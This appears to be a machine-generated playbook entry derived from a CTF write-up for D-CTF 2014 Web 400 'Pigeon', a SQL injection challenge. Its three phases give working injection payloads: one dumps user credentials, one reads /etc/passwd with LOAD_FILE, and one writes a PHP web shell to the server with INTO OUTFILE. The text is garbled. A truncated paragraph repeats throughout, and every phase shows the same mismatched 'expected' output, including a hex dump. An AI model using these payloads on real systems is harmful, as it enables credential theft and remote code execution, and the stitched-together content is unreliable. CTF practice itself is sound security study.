# D-CTF 2014: Web 400 – Pigeon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-85AF67216273030F`
> Repository: ctfs/write-ups-2014
> Original path: d-ctf-2014/web-400/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/d-ctf-2014/web-400/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** D CTF 2014
**Difficulty:** 

## Description

Visiting http://{target_ip}/ (when connected to the CTF VPN) redirects to http://{target_ip}/index.php/auth/login which presents a login screen. Since the form didn’t seem to be vulnerable to SQL injection, we clicked the ‘Register’ link and signed up for an account. The registration form contains a captcha image located at http://{target_ip}/captcha/1413716754.1985.jpg. Removing the filename from that URL results into http://{target_ip}/captcha/ which is an open directory listing that contains some previously generated captchas. Anway, after logging in, we’re presented with a list of files and their cost: Welcome to our file conversion service, yourusername! You are logged in now. Logout Wa

## Concept

Visiting http://{target_ip}/ (when connected to the CTF VPN) redirects to http://{target_ip}/index.php/auth/login which presents a login screen. Since the form didn’t seem to be vulnerable to SQL injection, we clicked the ‘Register’ link and signed up for an account. The registration form contains a captcha image located at http://{target_ip}/captcha/1413716754.1985.jpg. Removing the filename from that URL results into http://{target_ip}/captcha/ which is an open directory listing that contains some previously generated captchas. Anway, after logging in, we’re presented with a list of files and their cost: Welcome to our file conversion service, yourusername! You are logged in now. Logout Wa

## Objective

Reproduce the documented solution for D-CTF 2014: Web 400 – Pigeon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

wget, python, file

## Phases

### analysis: Write-up

Visiting http://{target_ip}/ (when connected to the CTF VPN) redirects to http://{target_ip}/index.php/auth/login which presents a login screen. Since the form didn’t seem to be vulnerable to SQL injection, we clicked the ‘Register’ link and signed up for an account. The registration form contains a captcha image located at http://{target_ip}/captcha/1413716754.1985.jpg. Removing the filename from that URL results into http://{target_ip}/captcha/ which is an open directory listing that contains

Documented artifact:
http://{target_ip}/index.php?id=3%20UNION%20ALL%20SELECT%201,concat(username,0x3a,password,0x3a,email),3%20FROM%20cms.users--

**Expected:** uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
4 -rw-r-----   1 root ubuntu   21 Oct 17 01:27 flag.txt
...
255044462d312e340a25c3a4c3bcc3b6c39f0a322030206f626a0a3c3c2f4c656e6774682033203020522f46696c7465722f466c6174654465636f64653e3e0a73747265616d0a789c2d88b10a83401044fbfd8aa92d2eb39b78e781042224bdb0901f88095808daf8fbd9e21898796f9814a7ec6024aba154c3b1c8bbc3d65ee2f8c9e4d2e734a0584e15fec1e5a550c2bf2395c62b6fd1c63e28372bb1036bf88313edeeab3c5d6699f107a0cc18670a656e6473747265616d0a656e646f626a0a0a332030206f626a0a3130350a656e646f626a0a0a352030206f626a0a3c3c2f4c656e6774682036203020522f46696c7465722f466c6174654465636f64652f4c656e6774683120393332303e3e0a73747265616d0a789ce5396b541be795f79b194948023d78088c008d18100f0102090ce62519d0180cc4e2e5805f4846e2616cc048766227ad6962c7b6fca249d649376ee336ed6e9a473dd8c91a278ee3363d7bd2366dbdbbedd93dad5dbb69daedd9c671b7a7e9eed98d61ef37120e769bec39db3d677fac9899efdefbddd777bffbddef9b2132bd2b048930032c78867604a672934cc900f00e00491eda1de15fdf9a9687f00d00a67e786a6447a1eba71f007059002ac5c8f63dc3cd3fad2b01d0228ff6dba3a1403069e5e10a00d3af51c7ca51243c73fb0525403a8f78dee88e
...
We need a new plague

### analysis: Write-up (command 2)

Visiting http://{target_ip}/ (when connected to the CTF VPN) redirects to http://{target_ip}/index.php/auth/login which presents a login screen. Since the form didn’t seem to be vulnerable to SQL injection, we clicked the ‘Register’ link and signed up for an account. The registration form contains a captcha image located at http://{target_ip}/captcha/1413716754.1985.jpg. Removing the filename from that URL results into http://{target_ip}/captcha/ which is an open directory listing that contains

Documented artifact:
http://{target_ip}/index.php?id=3%20UNION%20ALL%20SELECT%201,LOAD_FILE(%27/etc/passwd%27),3--

**Expected:** uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
4 -rw-r-----   1 root ubuntu   21 Oct 17 01:27 flag.txt
...
255044462d312e340a25c3a4c3bcc3b6c39f0a322030206f626a0a3c3c2f4c656e6774682033203020522f46696c7465722f466c6174654465636f64653e3e0a73747265616d0a789c2d88b10a83401044fbfd8aa92d2eb39b78e781042224bdb0901f88095808daf8fbd9e21898796f9814a7ec6024aba154c3b1c8bbc3d65ee2f8c9e4d2e734a0584e15fec1e5a550c2bf2395c62b6fd1c63e28372bb1036bf88313edeeab3c5d6699f107a0cc18670a656e6473747265616d0a656e646f626a0a0a332030206f626a0a3130350a656e646f626a0a0a352030206f626a0a3c3c2f4c656e6774682036203020522f46696c7465722f466c6174654465636f64652f4c656e6774683120393332303e3e0a73747265616d0a789ce5396b541be795f79b194948023d78088c008d18100f0102090ce62519d0180cc4e2e5805f4846e2616cc048766227ad6962c7b6fca249d649376ee336ed6e9a473dd8c91a278ee3363d7bd2366dbdbbedd93dad5dbb69daedd9c671b7a7e9eed98d61ef37120e769bec39db3d677fac9899efdefbddd777bffbddef9b2132bd2b048930032c78867604a672934cc900f00e00491eda1de15fdf9a9687f00d00a67e786a6447a1eba71f007059002ac5c8f63dc3cd3fad2b01d0228ff6dba3a1403069e5e10a00d3af51c7ca51243c73fb0525403a8f78dee88e
...
We need a new plague

### analysis: Write-up (command 3)

Visiting http://{target_ip}/ (when connected to the CTF VPN) redirects to http://{target_ip}/index.php/auth/login which presents a login screen. Since the form didn’t seem to be vulnerable to SQL injection, we clicked the ‘Register’ link and signed up for an account. The registration form contains a captcha image located at http://{target_ip}/captcha/1413716754.1985.jpg. Removing the filename from that URL results into http://{target_ip}/captcha/ which is an open directory listing that contains

Documented artifact:
http://{target_ip}/index.php?id=3%20UNION%20ALL%20SELECT%201%2C%27%3C%3Fphp%20header%28%22Content-Type%3A%20text%2Fplain%3Bcharset%3Dutf-8%22%29%3B%20echo%20system%28%24%5fGET%5B%22x%22%5D%29%3B%20%3F%3E%27%2C3%20INTO%20OUTFILE%20%27%2Fvar%2Fwww%2Fhtml%2Fcaptcha%2Fshell.php%27--

**Expected:** uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
4 -rw-r-----   1 root ubuntu   21 Oct 17 01:27 flag.txt
...
255044462d312e340a25c3a4c3bcc3b6c39f0a322030206f626a0a3c3c2f4c656e6774682033203020522f46696c7465722f466c6174654465636f64653e3e0a73747265616d0a789c2d88b10a83401044fbfd8aa92d2eb39b78e781042224bdb0901f88095808daf8fbd9e21898796f9814a7ec6024aba154c3b1c8bbc3d65ee2f8c9e4d2e734a0584e15fec1e5a550c2bf2395c62b6fd1c63e28372bb1036bf88313edeeab3c5d6699f107a0cc18670a656e6473747265616d0a656e646f626a0a0a332030206f626a0a3130350a656e646f626a0a0a352030206f626a0a3c3c2f4c656e6774682036203020522f46696c7465722f466c6174654465636f64652f4c656e6774683120393332303e3e0a73747265616d0a789ce5396b541be795f79b194948023d78088c008d18100f0102090ce62519d0180cc4e2e5805f4846e2616cc048766227ad6962c7b6fca249d649376ee336ed6e9a473dd8c91a278ee3363d7bd2366dbdbbedd93dad5dbb69daedd9c671b7a7e9eed98d61ef37120e769bec39db3d677fac9899efdefbddd777bffbddef9b2132bd2b048930032c78867604a672934cc900f00e00491eda1de15fdf9a9687f00d00a67e786a6447a1eba71f007059002ac5c8f63dc3cd3fad2b01d0228ff6dba3a1403069e5e10a00d3af51c7ca51243c73fb0525403a8f78dee88e
...
We need a new plague

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `d-ctf-2014/web-400/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/d-ctf-2014/web-400/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
